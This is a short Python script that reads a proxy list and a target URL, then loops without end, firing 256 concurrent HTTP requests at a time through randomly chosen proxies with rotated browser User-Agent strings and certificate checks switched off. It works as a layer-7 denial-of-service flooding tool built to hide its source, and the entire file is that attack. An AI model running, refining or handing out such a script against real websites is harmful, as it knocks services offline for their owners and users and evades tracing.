import os 
import random
import time
import requests
from requests.adapters import HTTPAdapter
from requests.packages.urllib3.util.retry import Retry
from concurrent.futures import ThreadPoolExecutor


os.system("clear")

print("your name")

time.sleep(3)

os.system("clear")

print("Starting now...")

time.sleep(2)

os.system("clear")
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Firefox/89.0",
    "Mozilla/5.0 (Windows NT 6.1; rv:85.0) Gecko/20100101 Firefox/85.0",
    "Mozilla/5.0 (Linux; Android 10; Pixel 4 XL) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Mobile Safari/537.36"
]


def load_proxies(proxy_file):
    print(f"Loading proxies {proxy_file}...")
    try:
        with open(proxy_file, 'r') as file:
            proxies = [line.strip() for line in file.readlines()]
        if not proxies:
            print("No proxies found")
        return proxies
    except FileNotFoundError:
        print(f"Error: Proxy file '{proxy_file}' was not found.")
        exit(1)


def fetch_url(url, proxies):
    print(f"Fetching URL: {url} with {len(proxies)} proxies loaded.")

    session = requests.Session()
    retries = Retry(total=5, backoff_factor=1, status_forcelist=[500, 502, 503, 504])
    adapter = HTTPAdapter(max_retries=retries)
    session.mount('https://', adapter)

   
    proxy = random.choice(proxies)  
    user_agent = random.choice(USER_AGENTS)  
    headers = {
        'User-Agent': user_agent
    }

    try:
        print(f"Attempting to fetch URL: {url} using proxy {proxy} with User-Agent: {user_agent}...")
        response = session.get(url, proxies={'http': proxy, 'https': proxy}, headers=headers, verify=False)  

       
        if response.status_code == 200:
            print(f"Success with proxy {proxy}!")
        else:
            print(f"Error: Proxy {proxy} returned status code {response.status_code}")
    except requests.exceptions.RequestException as e:
     
        print(f"Error with proxy {proxy}: {e}")
    



def process_fetch(url, proxies):
    print(f"Thread starting {url}...")
    fetch_url(url, proxies)


def main():
    
    proxy_file = input("Enter the path to proxies EXAMPLE proxie_list.txt: ").strip()
    url_to_fetch = input("Enter URL example https://example.com): ").strip()

    print(f"Starting on {url_to_fetch} with {proxy_file}...")

    
    proxies = load_proxies(proxy_file)

    if not proxies:
        print("No proxies available, exiting.")
        

    print(f"Loaded {len(proxies)} proxies. Starting... Press Ctrl+C to stop.")

    
    max_threads = 256

    
    with ThreadPoolExecutor(max_workers=max_threads) as executor:
        while True:
            
            futures = [executor.submit(process_fetch, url_to_fetch, proxies) for _ in range(max_threads)]
            
            
            for future in futures:
                future.result()  

            
            


if __name__ == "__main__":
    main()
